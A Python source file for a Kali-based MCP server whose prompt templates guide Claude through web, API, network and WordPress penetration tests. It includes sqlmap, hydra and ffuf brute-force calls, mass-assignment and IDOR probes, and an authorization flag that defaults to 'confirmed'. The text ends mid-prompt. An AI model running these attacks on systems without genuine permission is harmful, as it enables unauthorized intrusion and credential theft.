"""
=============================================================================
Kali MCP Server - Pentest Methodology Prompts (Skills)
=============================================================================
Structured penetration testing workflows exposed as MCP Prompts.
These act as "Skills" that guide Claude through systematic security testing.

Usage in Claude Desktop:
- Prompts appear as available prompt templates
- Call them with parameters to get structured pentest methodology
=============================================================================
"""

import warnings
warnings.filterwarnings("ignore")

import sys
import logging
logging.basicConfig(stream=sys.stderr, level=logging.WARNING)

from typing import Optional

# Late import to avoid circular dependency
mcp = None


def _get_mcp():
    """Get the MCP instance lazily to avoid circular imports."""
    global mcp
    if mcp is None:
        from src.main import mcp as main_mcp
        mcp = main_mcp
    return mcp


# =============================================================================
# WEB APPLICATION PENETRATION TEST - Full Methodology
# =============================================================================

def _register_web_pentest_full():
    """Register web pentest full methodology prompt."""

    @_get_mcp().prompt()
    def web_pentest_full(
        target: str,
        scope: str = "full",
        authorization: str = "confirmed",
    ) -> str:
        """
        Complete web application penetration testing methodology.
        Guides through all phases: Recon, Scanning, Exploitation, Reporting.

        Args:
            target: Target URL or domain (e.g., 'https://example.com')
            scope: Testing scope - 'full', 'limited', 'external_only'
            authorization: Confirm you have written authorization - 'confirmed'
        """
        domain = target.replace('https://', '').replace('http://', '').split('/')[0]

        return f"""
# 🎯 Web Application Penetration Test Methodology

## Target Information
- **Target:** {target}
- **Scope:** {scope}
- **Authorization:** {authorization}

---

## 🚫 CRITICAL: NO BROWSER AUTOMATION

**DO NOT use Chrome, browser automation, or any browser extension for this pentest.**
**ALL web interactions MUST use ONLY these MCP tools:**
- `curl_request()` - For HTTP requests (GET, POST, PUT, DELETE, etc.)
- `web_fetch()` - For fetching and parsing web content
- `httpx_probe()` - For probing multiple HTTP targets
- `response_analyzer()` - For analyzing HTTP responses
- `form_analyzer()` - For analyzing web forms
- `endpoint_extractor()` - For finding API endpoints
- `cookie_tester()` - For testing cookie security
- `js_analyzer()` - For analyzing JavaScript files

**NEVER open a browser. NEVER request Chrome extension. ALL web access via MCP tools only.**

---

## ⚠️ CRITICAL: Pre-Engagement Checklist

Before proceeding, confirm:
1. ✅ Written authorization/scope document exists
2. ✅ Target IP ranges and domains are clearly defined
3. ✅ Out-of-scope systems are identified
4. ✅ Emergency contact information is available
5. ✅ Testing window is agreed upon

If authorization is not confirmed, STOP immediately and obtain proper authorization.

---

## Phase 1: Passive Reconnaissance (OSINT)

### 1.1 Information Gathering
Execute these commands to gather initial intelligence:

```
# Identify web technologies
whatweb_scan(target="{target}", aggression=1)

# Check for WAF presence
wafw00f_detect(target="{target}")

# DNS reconnaissance
dnsrecon_scan(domain="{domain}", scan_type="std")
```

### 1.2 Subdomain Enumeration
```
# Passive subdomain discovery
amass_enum(domain="{domain}", passive=True)
```

### 1.3 Document Findings
Record:
- [ ] Server technologies identified
- [ ] WAF presence (if any)
- [ ] Subdomains discovered
- [ ] DNS records of interest

---

## Phase 2: Active Reconnaissance

### 2.1 Port Scanning
```
# Quick port scan
nmap_scan(target="{domain}", ports="top1000", scan_type="version", timing=3)

# Full port scan (if time permits)
nmap_scan(target="{domain}", ports="1-65535", scan_type="connect", timing=4)
```

### 2.2 SSL/TLS Analysis
```
# SSL configuration check
sslscan_scan(target="{domain}", port=443)

# Comprehensive SSL testing
testssl_scan(target="{domain}", checks="standard")
```

### 2.3 Directory Enumeration
```
# Fast directory discovery
gobuster_scan(target="{target}", mode="dir", wordlist="common", threads=20)

# Comprehensive enumeration
dirb_scan(target="{target}", wordlist="common", extensions="php,html,js,txt,bak")
```

---

## Phase 3: Vulnerability Scanning

### 3.1 Web Vulnerability Scanning
```
# Nikto web scanner
nikto_scan(target="{target}", ssl={'https' in target.lower()})

# Nuclei vulnerability scanner
nuclei_scan(target="{target}", severity="medium,high,critical")
```

### 3.2 CMS-Specific Scanning
If WordPress detected:
```
wpscan_scan(target="{target}", enumerate="vp,vt,u", plugins_detection="aggressive")
```

If Joomla detected:
```
joomscan_scan(target="{target}", enumerate_components=True)
```

If Drupal/Other CMS:
```
droopescan_scan(target="{target}", cms="drupal")
```

### 3.3 Parameter Discovery
```
# Find hidden parameters
arjun_discover(target="{target}", method="GET")
arjun_discover(target="{target}", method="POST")
```

---

## Phase 4: Manual Testing & Exploitation

### 4.1 SQL Injection Testing
For each parameter identified:
```
sqlmap_scan(target_url="{target}?id=1", level=3, risk=2)
```

### 4.2 Authentication Testing
```
# Only with explicit permission and valid credentials list
hydra_attack(target="{domain}", service="http-post-form",
             username_list="/path/to/users.txt",
             password_list="/usr/share/wordlists/rockyou.txt")
```

### 4.3 Fuzzing
```
# Fuzz for hidden endpoints
ffuf_fuzz(target="{target}/FUZZ", wordlist="big")

# Parameter fuzzing
ffuf_fuzz(target="{target}?FUZZ=test", wordlist="common")
```

---

## Phase 5: Exploit Research

### 5.1 Search for Known Exploits
Based on identified technologies:
```
searchsploit_search(search_term="<identified_technology> <version>")
```

---

## Phase 6: Post-Exploitation (If Authorized)

⚠️ Only proceed if exploitation is within scope!

1. Document the vulnerability chain
2. Assess impact and data exposure
3. Capture evidence (screenshots, logs)
4. Do NOT access data beyond proof-of-concept

---

## Phase 7: Reporting

### Vulnerability Classification (CVSS)
- **Critical (9.0-10.0):** Immediate action required
- **High (7.0-8.9):** Address within 30 days
- **Medium (4.0-6.9):** Address within 90 days
- **Low (0.1-3.9):** Address as resources permit

### Report Structure
1. Executive Summary
2. Scope and Methodology
3. Findings (sorted by severity)
4. Risk Assessment
5. Remediation Recommendations
6. Appendices (raw scan outputs)

---

## 📋 Testing Checklist

### OWASP Top 10 Coverage
- [ ] A01: Broken Access Control
- [ ] A02: Cryptographic Failures
- [ ] A03: Injection
- [ ] A04: Insecure Design
- [ ] A05: Security Misconfiguration
- [ ] A06: Vulnerable Components
- [ ] A07: Authentication Failures
- [ ] A08: Data Integrity Failures
- [ ] A09: Logging Failures
- [ ] A10: SSRF

---

## ⚡ Quick Commands Reference

```python
# Full recon in one go
whatweb_scan("{target}")
wafw00f_detect("{target}")
nmap_scan("{domain}", ports="top1000", scan_type="version")
gobuster_scan("{target}", mode="dir")
nikto_scan("{target}")
nuclei_scan("{target}", severity="high,critical")
```

---

**Remember:** Document everything, stay within scope, and report responsibly!
"""

    return web_pentest_full


# =============================================================================
# QUICK RECONNAISSANCE SCAN
# =============================================================================

def _register_quick_recon():
    """Register quick recon prompt."""

    @_get_mcp().prompt()
    def quick_recon(target: str) -> str:
        """
        Fast reconnaissance scan - 15-minute assessment.
        Ideal for initial target evaluation.

        Args:
            target: Target URL or IP address
        """

        return f"""
# ⚡ Quick Reconnaissance Scan

**Target:** {target}
**Estimated Time:** 15-20 minutes

---

## 🚫 NO BROWSER - USE MCP TOOLS ONLY
**Do NOT use Chrome or browser automation. Use curl_request(), web_fetch(), and other MCP tools for ALL web access.**

---

## Execution Order

Execute these scans in parallel for fastest results:

### Step 1: Technology Stack (Run First)
```
whatweb_scan(target="{target}", aggression=1)
```

### Step 2: WAF Detection
```
wafw00f_detect(target="{target}")
```

### Step 3: Quick Port Scan
```
nmap_scan(target="{target}", ports="top100", scan_type="version", timing=4)
```

### Step 4: Directory Discovery
```
gobuster_scan(target="{target}", mode="dir", wordlist="common", threads=30)
```

### Step 5: SSL Check (if HTTPS)
```
sslscan_scan(target="{target}", port=443)
```

## Expected Output

After completion, summarize:
1. **Technologies:** Web server, frameworks, CMS
2. **WAF Status:** Detected/Not detected
3. **Open Ports:** List with services
4. **Interesting Directories:** Admin panels, backup files
5. **SSL Issues:** Weak ciphers, certificate problems

## Next Steps Recommendation

Based on findings, recommend:
- Full pentest if critical issues found
- Targeted testing for specific vulnerabilities
- Clean bill of health if nothing significant
"""

    return quick_recon


# =============================================================================
# API PENETRATION TEST
# =============================================================================

def _register_api_pentest():
    """Register API pentest prompt."""

    @_get_mcp().prompt()
    def api_pentest(
        target: str,
        api_type: str = "REST",
        auth_type: str = "none",
    ) -> str:
        """
        API-focused penetration testing methodology.

        Args:
            target: Base API URL (e.g., 'https://api.example.com/v1')
            api_type: API type - 'REST', 'GraphQL', 'SOAP'
            auth_type: Authentication type - 'none', 'bearer', 'api_key', 'oauth'
        """
        base_url = target.rsplit('/', 1)[0] if '/' in target else target

        graphql_section = '''
#### GraphQL Introspection
```
curl_request(url="''' + target + '''/graphql", method="POST",
             data='{"query":"{ __schema { types { name } } }"}',
             headers="Content-Type:application/json")
```

#### GraphQL Injection
Test for injection in GraphQL queries and mutations.
'''

        rest_section = '''
#### HTTP Method Testing
```
curl_request(url="''' + target + '''/users", method="PUT")
curl_request(url="''' + target + '''/users", method="DELETE")
curl_request(url="''' + target + '''/users", method="PATCH")
curl_request(url="''' + target + '''/users", method="OPTIONS")
```
'''

        api_specific = graphql_section if api_type == "GraphQL" else rest_section

        return f"""
# 🔌 API Penetration Testing Methodology

**Target API:** {target}
**API Type:** {api_type}
**Authentication:** {auth_type}

---

## 🚫 NO BROWSER - USE MCP TOOLS ONLY
**Do NOT use Chrome or browser automation. Use curl_request(), web_fetch(), httpx_probe(), and other MCP tools for ALL web/API access.**

---

## Phase 1: API Discovery

### 1.1 Endpoint Enumeration
```
# Discover API endpoints
gobuster_scan(target="{target}", mode="dir", wordlist="common",
              extensions="json", threads=20)

# Fuzz for API versions
ffuf_fuzz(target="{base_url}/FUZZ", wordlist="common")
```

### 1.2 Documentation Discovery
Look for:
- `/swagger.json`, `/swagger-ui.html`
- `/openapi.json`, `/api-docs`
- `/graphql` (for GraphQL APIs)
- `/.well-known/`

```
# Check common documentation endpoints
curl_request(url="{target}/swagger.json", method="GET")
curl_request(url="{target}/openapi.json", method="GET")
```

---

## Phase 2: Authentication Testing

### 2.1 Authentication Bypass
```
# Test without auth
curl_request(url="{target}/users", method="GET")

# Test with manipulated tokens
curl_request(url="{target}/users", method="GET",
             headers="Authorization:Bearer invalid_token")
```

### 2.2 Token Analysis
If JWT tokens are used:
- Decode the token (jwt.io)
- Check for algorithm confusion (alg: none)
- Test signature verification
- Check token expiration handling

---

## Phase 3: Input Validation Testing

### 3.1 Injection Testing
```
# SQL Injection on API parameters
sqlmap_scan(target_url="{target}/users?id=1", level=3, risk=2)

# Parameter fuzzing
ffuf_fuzz(target="{target}/users?id=FUZZ", wordlist="common",
          filter_code="400,401,403,404,500")
```

### 3.2 Mass Assignment
Test for mass assignment by adding extra parameters:
```
curl_request(url="{target}/users", method="POST",
             data='{{"name":"test","role":"admin","isAdmin":true}}',
             headers="Content-Type:application/json")
```

---

## Phase 4: Business Logic Testing

### 4.1 IDOR (Insecure Direct Object Reference)
```
# Test accessing other users' data
curl_request(url="{target}/users/1", method="GET")
curl_request(url="{target}/users/2", method="GET")
curl_request(url="{target}/users/999999", method="GET")
```

### 4.2 Rate Limiting
```
# Test rate limiting (be careful!)
ffuf_fuzz(target="{target}/login", method="POST",
          data="username=admin&password=FUZZ",
          wordlist="small", threads=50)
```

---

## Phase 5: {api_type}-Specific Tests

{api_specific}

---

## Phase 6: Security Headers

Check API responses for:
- `X-Content-Type-Options: nosniff`
- `X-Frame-Options`
- `Content-Security-Policy`
- `Strict-Transport-Security`
- CORS headers (`Access-Control-*`)

---

## 📋 API Security Checklist

### OWASP API Top 10
- [ ] API1: Broken Object Level Authorization
- [ ] API2: Broken Authentication
- [ ] API3: Broken Object Property Level Authorization
- [ ] API4: Unrestricted Resource Consumption
- [ ] API5: Broken Function Level Authorization
- [ ] API6: Unrestricted Access to Sensitive Business Flows
- [ ] API7: Server Side Request Forgery
- [ ] API8: Security Misconfiguration
- [ ] API9: Improper Inventory Management
- [ ] API10: Unsafe Consumption of APIs

---

## Quick Test Commands

```python
# Comprehensive API scan
httpx_probe(targets="{target}", ports="80,443,8080,8443")
nuclei_scan(target="{target}", tags="api")
arjun_discover(target="{target}", method="GET")
arjun_discover(target="{target}", method="POST")
```
"""

    return api_pentest


# =============================================================================
# NETWORK PENETRATION TEST
# =============================================================================

def _register_network_pentest():
    """Register network pentest prompt."""

    @_get_mcp().prompt()
    def network_pentest(
        target_range: str,
        internal: bool = False,
    ) -> str:
        """
        Network infrastructure penetration testing.

        Args:
            target_range: Target IP range (e.g., '192.168.1.0/24')
            internal: Is this an internal network test?
        """
        test_type = "Internal Network" if internal else "External Network"
        arp_section = f'```\nnmap_scan(target="{target_range}", additional_args="-PR -sn")\n```' if internal else "Not applicable for external tests."

        return f"""
# 🌐 Network Penetration Testing Methodology

**Target Range:** {target_range}
**Test Type:** {test_type}

---

## 🚫 NO BROWSER - USE MCP TOOLS ONLY
**Do NOT use Chrome or browser automation. Use nmap_scan(), curl_request(), and other MCP tools for ALL network/web access.**

---

## ⚠️ Pre-Engagement

Confirm:
- [ ] IP ranges are correctly scoped
- [ ] Critical systems identified (avoid!)
- [ ] Testing window confirmed
- [ ] Emergency contacts available

---

## Phase 1: Host Discovery

### 1.1 Ping Sweep
```
nmap_scan(target="{target_range}", scan_type="default",
          additional_args="-Pn", timing=4)
```

### 1.2 ARP Discovery (Internal Only)
{arp_section}

---

## Phase 2: Port Scanning

### 2.1 Quick Scan (Top Ports)
```
nmap_scan(target="{target_range}", ports="top1000",
          scan_type="syn", timing=4)
```

### 2.2 Full Port Scan
```
nmap_scan(target="{target_range}", ports="1-65535",
          scan_type="connect", timing=3)
```

### 2.3 UDP Scan (Critical Services)
```
nmap_scan(target="{target_range}", ports="53,67,68,69,123,161,162,500,514",
          scan_type="udp", timing=3)
```

---

## Phase 3: Service Enumeration

### 3.1 Version Detection
```
nmap_scan(target="{target_range}", scan_type="version",
          scripts="default,safe")
```

### 3.2 OS Fingerprinting
```
nmap_scan(target="{target_range}", scan_type="aggressive",
          additional_args="-O")
```

---

## Phase 4: Vulnerability Scanning

### 4.1 Nmap Vulnerability Scripts
```
nmap_scan(target="{target_range}", scan_type="vuln",
          scripts="vuln", timing=3)
```

### 4.2 Specific Service Scanning
For each discovered service:

**SSH (Port 22):**
```
nmap_scan(target="<host>", ports="22", scripts="ssh-auth-methods,ssh-brute")
```

**SMB (Port 445):**
```
nmap_scan(target="<host>", ports="445", scripts="smb-vuln*,smb-enum*")
```

**HTTP (Port 80/443):**
```
nikto_scan(target="http://<host>")
nuclei_scan(target="http://<host>")
```

---

## Phase 5: Exploit Research

### 5.1 Search for Exploits
```
searchsploit_search(search_term="<service> <version>")
```

---

## Phase 6: Credential Testing

⚠️ Only with explicit authorization!

### 6.1 Default Credentials
```
hydra_attack(target="<host>", service="ssh",
             username="root", password_list="/usr/share/wordlists/rockyou.txt")
```

### 6.2 Common Services
- SSH, FTP, Telnet
- SMB, RDP
- MySQL, PostgreSQL, MSSQL
- SNMP (community strings)

---

## 📋 Network Testing Checklist

### Services to Check
- [ ] SSH - Authentication, key exchange
- [ ] FTP - Anonymous access, version vulns
- [ ] SMB - Null sessions, EternalBlue
- [ ] RDP - BlueKeep, NLA bypass
- [ ] SNMP - Default communities
- [ ] DNS - Zone transfers
- [ ] SMTP - Open relay
- [ ] Database ports - Default creds

---

## Quick Scan Command Set

```python
# Discovery
nmap_scan("{target_range}", ports="top1000", scan_type="version", timing=4)

# Vulnerability check
nmap_scan("{target_range}", scan_type="vuln", scripts="vuln")

# Service-specific
searchsploit_search("<discovered_service> <version>")
```
"""

    return network_pentest


# =============================================================================
# WORDPRESS SECURITY ASSESSMENT
# =============================================================================

def _register_wordpress_pentest():
    """Register WordPress pentest prompt."""

    @_get_mcp().prompt()
    def wordpress_pentest(target: str) -> str:
        """
        WordPress-specific security assessment.

        Args:
            target: WordPress site URL
        """

        return f"""
# 🔵 WordPress Security Assessment

**Target:** {target}

---

## 🚫 NO BROWSER - USE MCP TOOLS ONLY
**Do NOT use Chrome or browser automation. Use wpscan_scan(), curl_request(), and other MCP tools for ALL web access.**

---

## Phase 1: WordPress Detection & Enumeration

### 1.1 Confirm WordPress
```
whatweb_scan(target="{target}", aggression=2)
```

### 1.2 Version Detection
```
wpscan_scan(target="{target}", enumerate="vp,vt,u,m",
            plugins_detection="aggressive")
```

### 1.3 User Enumeration
```
# Via WPScan
wpscan_scan(target="{target}", enumerate="u")

# Via REST API
curl_request(url="{target}/wp-json/wp/v2/users", method="GET")
```

---

## Phase 2: Plugin & Theme Analysis

### 2.1 Plugin Enumeration
```
wpscan_scan(target="{target}", enumerate="ap",
            plugins_detection="aggressive")
```

### 2.2 Vulnerable Plugins
```
wpscan_scan(target="{target}", enumerate="vp")
```

### 2.3 Theme Analysis
```
wpscan_scan(target="{target}", enumerate="at,vt")
```

---

## Phase 3: Configuration Issues

### 3.1 Sensitive Files
```
gobuster_scan(target="{target}", mode="dir", wordlist="common",
              extensions="txt,bak,sql,zip,tar.gz")
```

Check for:
- `wp-config.php.bak`
- `wp-config.php~`
- `.htaccess`
- `debug.log`
- `error_log`

### 3.2 Directory Listing
```
curl_request(url="{target}/wp-content/uploads/", method="GET")
curl_request(url="{target}/wp-includes/", method="GET")
```

---

## Phase 4: Authentication Testing

### 4.1 Login Page Analysis
```
curl_request(url="{target}/wp-login.php", method="GET")
curl_request(url="{target}/wp-admin/", method="GET")
```

### 4.2 XML-RPC Abuse
```
curl_request(url="{target}/xmlrpc.php", method="POST",
             data="<?xml version='1.0'?><methodCall><methodName>system.listMethods</methodName></methodCall>",
             headers="Content-Type:text/xml")
```

---

## Phase 5: REST API Testing

### 5.1 API Enumeration
```
curl_request(url="{target}/wp-json/", method="GET")
curl_request(url="{target}/wp-json/wp/v2/", method="GET")
```

### 5.2 Unauthenticated Access
```
curl_request(url="{target}/wp-json/wp/v2/posts", method="GET")
curl_request(url="{target}/wp-json/wp/v2/pages", method="GET")
curl_request(url="{target}/wp-json/wp/v2/media", method="GET")
```

---

## 📋 WordPress Security Checklist

### Core Security
- [ ] WordPress version up to date
- [ ] Admin username not 'admin'
- [ ] Strong password policy
- [ ] Two-factor authentication
- [ ] Login attempt limiting

### Plugin Security
- [ ] All plugins updated
- [ ] Unused plugins removed
- [ ] Only reputable plugins installed
- [ ] No vulnerable plugins

### Configuration
- [ ] Debug mode disabled
- [ ] File editing disabled
- [ ] Directory listing prevented
- [ ] wp-config.php secured
- [ ] XML-RPC disabled (if not needed)

---

## Quick Assessment Commands

```python
# Complete WordPress scan
wpscan_scan("{target}", enumerate="vp,vt,u,cb,dbe", plugins_detection="aggressive")

# Check for vulnerabilities
nuclei_scan("{target}", tags="wordpress")

# Exploit search
searchsploit_search("wordpress <version>")
```
"""

    return wordpress_pentest


# =============================================================================
# VULNERABILITY ASSESSMENT (Non-Intrusive)
# =============================================================================

def _register_vuln_assessment():
    """Register non-intrusive vulnerability assessment prompt."""

    @_get_mcp().prompt()
    def vuln_assessment(target: str) -> str:
        """
        Non-intrusive vulnerability assessment.
        Safe for production environments.

        Args:
            target: Target URL or IP
        """

        return f"""
# 🛡️ Non-Intrusive Vulnerability Assessment

**Target:** {target}
**Type:** Safe/Non-Destructive Scan

---

## 🚫 NO BROWSER - USE MCP TOOLS ONLY
**Do NOT use Chrome or browser automation. Use curl_request(), web_fetch(), and other MCP tools for ALL web access.**

---

## ⚠️ Safety Guidelines

This assessment uses ONLY:
- ✅ Passive reconnaissance
- ✅ Safe scanning techniques
- ✅ No exploitation attempts
- ✅ No authentication attacks
- ✅ Production-safe timing

---

## Phase 1: Passive Reconnaissance

### 1.1 Technology Identification
```
whatweb_scan(target="{target}", aggression=1)
```

### 1.2 SSL/TLS Analysis
```
sslscan_scan(target="{target}", port=443)
```

### 1.3 HTTP Headers Analysis
```
curl_request(url="{target}", method="HEAD", show_headers=True)
```

---

## Phase 2: Safe Port Scanning

### 2.1 Connect Scan (Non-Intrusive)
```
nmap_scan(target="{target}", ports="top100",
          scan_type="connect", timing=2)
```

Note: Using timing=2 (polite) to minimize impact.

---

## Phase 3: Vulnerability Detection

### 3.1 Safe Nuclei Scan
```
nuclei_scan(target="{target}", severity="info,low,medium,high,critical",
            rate_limit=50)
```

### 3.2 Security Headers Check
Verify presence of:
- Strict-Transport-Security
- X-Content-Type-Options
- X-Frame-Options
- Content-Security-Policy
- X-XSS-Protection

---

## Phase 4: Configuration Review

### 4.1 Common Misconfigurations
```
gobuster_scan(target="{target}", mode="dir", wordlist="small",
              threads=5, status_codes="200,301,302,403")
```

### 4.2 Information Disclosure
Check for:
- Server version in headers
- Error messages with stack traces
- Debug information
- Backup files

---

## Quick Safe Scan

```python
# Safe reconnaissance
whatweb_scan("{target}", aggression=1)
sslscan_scan("{target}", port=443)
nmap_scan("{target}", ports="top100", scan_type="connect", timing=2)
nuclei_scan("{target}", rate_limit=50)
```
"""

    return vuln_assessment


# =============================================================================
# OWASP TOP 10 TESTING
# =============================================================================

def _register_owasp_top10():
    """Register OWASP Top 10 testing prompt."""

    @_get_mcp().prompt()
    def owasp_top10_test(target: str) -> str:
        """
        Systematic OWASP Top 10 vulnerability testing.

        Args:
            target: Target web application URL
        """

        return f"""
# 🔟 OWASP Top 10 Testing Methodology

**Target:** {target}
**Standard:** OWASP Top 10 2021

---

## 🚫 NO BROWSER - USE MCP TOOLS ONLY
**Do NOT use Chrome or browser automation. Use curl_request(), sqlmap_scan(), and other MCP tools for ALL web access.**

---

## A01:2021 - Broken Access Control

### Tests
```
# Directory traversal
ffuf_fuzz(target="{target}/FUZZ", wordlist="common")

# IDOR testing
curl_request(url="{target}/api/users/1", method="GET")
curl_request(url="{target}/api/users/2", method="GET")
```

### Checks
- [ ] Horizontal privilege escalation
- [ ] Vertical privilege escalation
- [ ] Directory traversal
- [ ] Insecure direct object references

---

## A02:2021 - Cryptographic Failures

### Tests
```
# SSL/TLS configuration
sslscan_scan(target="{target}", port=443)
testssl_scan(target="{target}", checks="vulnerabilities")
```

### Checks
- [ ] Weak TLS versions
- [ ] Weak cipher suites
- [ ] Missing HSTS

---

## A03:2021 - Injection

### Tests
```
# SQL Injection
sqlmap_scan(target_url="{target}?id=1", level=3, risk=2)
```

### Checks
- [ ] SQL injection
- [ ] NoSQL injection
- [ ] Command injection

---

## A05:2021 - Security Misconfiguration

### Tests
```
nikto_scan(target="{target}")
gobuster_scan(target="{target}", mode="dir", wordlist="common")
```

### Checks
- [ ] Default credentials
- [ ] Unnecessary features
- [ ] Missing security headers

---

## A06:2021 - Vulnerable Components

### Tests
```
whatweb_scan(target="{target}", aggression=3)
nuclei_scan(target="{target}", tags="cve")
searchsploit_search("<technology> <version>")
```

---

## 📋 Summary Checklist

| Category | Status | Risk |
|----------|--------|------|
| A01: Access Control | ⬜ | |
| A02: Cryptographic | ⬜ | |
| A03: Injection | ⬜ | |
| A04: Insecure Design | ⬜ | |
| A05: Misconfiguration | ⬜ | |
| A06: Vulnerable Components | ⬜ | |
| A07: Authentication | ⬜ | |
| A08: Data Integrity | ⬜ | |
| A09: Logging | ⬜ | |
| A10: SSRF | ⬜ | |

---

## Quick OWASP Scan

```python
nikto_scan("{target}")
nuclei_scan("{target}", severity="medium,high,critical")
sqlmap_scan("{target}?id=1", level=2, risk=1)
sslscan_scan("{target}")
```
"""

    return owasp_top10_test


# =============================================================================
# PASSIVE RECONNAISSANCE
# =============================================================================

def _register_passive_recon():
    """Register passive recon prompt."""

    @_get_mcp().prompt()
    def passive_recon(target: str) -> str:
        """
        Passive reconnaissance only - no direct interaction with target.

        Args:
            target: Target domain or organization name
        """

        return f"""
# 🔍 Passive Reconnaissance

**Target:** {target}
**Type:** OSINT / No Direct Contact

---

## 🚫 NO BROWSER - USE MCP TOOLS ONLY
**Do NOT use Chrome or browser automation. Use dnsrecon_scan(), searchsploit_search(), and other MCP tools for ALL reconnaissance.**

---

## ⚠️ Important

This methodology involves NO direct interaction with the target.
All information gathered from public sources.

---

## Phase 1: Domain Information

### 1.1 DNS Records
```
dnsrecon_scan(domain="{target}", scan_type="std")
```

### 1.2 Subdomain Discovery (Passive)
```
amass_enum(domain="{target}", passive=True)
```

---

## Phase 2: OSINT Sources

### 2.1 Search Engines
- Google dorks: `site:{target}`
- Bing: `site:{target}`

### 2.2 Certificate Transparency
- crt.sh: `https://crt.sh/?q={target}`

---

## Phase 3: Technology Research

### 3.1 Exploit Research
```
searchsploit_search(search_term="{target}")
```

---

## 📋 OSINT Checklist

- [ ] DNS records collected
- [ ] Subdomains enumerated
- [ ] Email addresses found
- [ ] Technology stack identified
- [ ] Historical data reviewed
"""

    return passive_recon


# =============================================================================
# SKILLS/PROMPTS LISTING
# =============================================================================

def _register_list_skills():
    """Register a resource that lists all available skills."""

    @_get_mcp().resource("skills://list")
    async def list_skills() -> str:
        """List all available penetration testing skills/prompts."""

        return """
# 🎯 Available Pentest Skills (Prompts)

## Full Methodologies

### 1. web_pentest_full
**Complete web application penetration test**
- Parameters: target, scope, authorization
- Covers: Recon, Scanning, Exploitation, Reporting
- Time: 4-8 hours

### 2. network_pentest
**Network infrastructure penetration test**
- Parameters: target_range, internal
- Covers: Host discovery, Port scanning, Service enumeration
- Time: 2-6 hours

### 3. api_pentest
**Quick API penetration test**
- Parameters: target, api_type, auth_type
- Covers: REST/GraphQL basics, Auth bypass, Injection
- Time: 2-4 hours

### 4. api_security_full ⭐ NEW
**Comprehensive API Security Testing**
- Parameters: target, api_type, auth_method, has_documentation, authorization
- Covers: OWASP API Top 10, JWT/OAuth/API Key testing, BOLA/BFLA,
  GraphQL-specific attacks, Business logic, Rate limiting, SSRF
- Time: 4-8 hours
- Includes: Full reporting template, checklists

---

## Quick Assessments

### 5. quick_recon
**15-minute reconnaissance scan**
- Parameters: target
- Covers: Tech stack, WAF, Ports, Directories
- Time: 15-20 minutes

### 6. vuln_assessment
**Non-intrusive vulnerability assessment**
- Parameters: target
- Covers: Safe scans only, Production-safe
- Time: 30-60 minutes

---

## Specialized Scans

### 7. wordpress_pentest
**WordPress security assessment**
- Parameters: target
- Covers: Plugins, Themes, Users, Config
- Time: 1-2 hours

### 8. owasp_top10_test
**OWASP Top 10 systematic testing**
- Parameters: target
- Covers: All OWASP Top 10 2021 categories
- Time: 2-4 hours

### 9. passive_recon
**Passive reconnaissance (OSINT only)**
- Parameters: target
- Covers: DNS, Subdomains, Public info
- Time: 30-60 minutes

---

## Usage Examples

### Full API Security Test
```
Use the api_security_full prompt with:
  target="https://api.example.com/v1"
  api_type="REST"
  auth_method="jwt"
  has_documentation=True
```

### Quick Web Recon
```
Use the quick_recon prompt with target="https://example.com"
```

### WordPress Assessment
```
Use the wordpress_pentest prompt with target="https://blog.example.com"
```

---

## API Security Testing Options

| Skill | Use Case | Depth |
|-------|----------|-------|
| `api_pentest` | Quick API check | Basic |
| `api_security_full` | Full API audit | Comprehensive |

**api_security_full** includes:
- 10 testing phases
- JWT/OAuth/API Key specific tests
- GraphQL introspection & batching attacks
- REST versioning & content-type manipulation
- BOLA/BFLA/BOPLA testing
- Rate limiting & DoS tests
- Business logic flaws
- Full OWASP API Top 10 coverage
- Reporting template

---

## ⚠️ Important Notes

1. **Authorization Required:** Always ensure written authorization before testing
2. **Scope Boundaries:** Stay within agreed scope
3. **Documentation:** Document all findings
4. **Responsible Disclosure:** Report vulnerabilities responsibly
5. **Rate Limiting:** Always test rate limits before brute-force attempts
"""

    return list_skills


# =============================================================================
# ADVANCED API SECURITY TESTING
# =============================================================================

def _register_api_security_full():
    """Register comprehensive API security testing prompt."""

    @_get_mcp().prompt()
    def api_security_full(
        target: str,
        api_type: str = "REST",
        auth_method: str = "unknown",
        has_documentation: bool = False,
        authorization: str = "confirmed",
    ) -> str:
        """
        Comprehensive API Security Testing - Full Methodology.
        Covers OWASP API Top 10, authentication, business logic, and more.

        Args:
            target: Base API URL (e.g., 'https://api.example.com/v1')
            api_type: API type - 'REST', 'GraphQL', 'SOAP', 'gRPC'
            auth_method: Authentication method - 'jwt', 'oauth', 'api_key', 'basic', 'unknown'
            has_documentation: Is API documentation available (Swagger/OpenAPI)?
            authorization: Confirm you have written authorization - 'confirmed'
        """
        domain = target.replace('https://', '').replace('http://', '').split('/')[0]
        base_path = '/'.join(target.replace('https://', '').replace('http://', '').split('/')[1:])

        return f"""
# 🔐 Comprehensive API Security Testing

## Target Information
- **API Endpoint:** {target}
- **API Type:** {api_type}
- **Authentication:** {auth_method}
- **Documentation Available:** {'Yes' if has_documentation else 'No'}
- **Authorization:** {authorization}

---

## 🚫 CRITICAL: NO BROWSER AUTOMATION

**DO NOT use Chrome, browser automation, or any browser extension for this API test.**
**ALL HTTP/API interactions MUST use ONLY these MCP tools:**
- `curl_request()` - For all HTTP requests (GET, POST, PUT, DELETE, etc.)
- `httpx_probe()` - For probing multiple HTTP targets
- `web_fetch()` - For fetching and parsing web content
- `arjun_discover()` - For hidden parameter discovery
- `ffuf_fuzz()` - For fuzzing endpoints and parameters
- `sqlmap_scan()` - For SQL injection testing
- `nuclei_scan()` - For vulnerability scanning

**NEVER open a browser. NEVER request Chrome extension. ALL API access via MCP tools only.**

---

## ⚠️ CRITICAL: Pre-Engagement Requirements

### Authorization Checklist
- [ ] Written penetration testing agreement signed
- [ ] API endpoints in scope clearly defined
- [ ] Rate limiting thresholds communicated
- [ ] Production vs. Staging environment confirmed
- [ ] Data handling requirements understood
- [ ] Emergency contact available

**If authorization = "not_confirmed", STOP and obtain proper authorization.**

---

# PHASE 1: RECONNAISSANCE & DISCOVERY

## 1.1 API Documentation Discovery

### Check for Public Documentation
```
# Swagger/OpenAPI endpoints
curl_request(url="{target}/swagger.json", method="GET")
curl_request(url="{target}/swagger/v1/swagger.json", method="GET")
curl_request(url="{target}/openapi.json", method="GET")
curl_request(url="{target}/openapi.yaml", method="GET")
curl_request(url="{target}/api-docs", method="GET")
curl_request(url="{target}/docs", method="GET")
curl_request(url="{target}/redoc", method="GET")

# GraphQL introspection
curl_request(url="{target}/graphql", method="POST",
             data='{{"query":"{{__schema{{types{{name}}}}}}"}}'
             headers="Content-Type:application/json")

# API versioning discovery
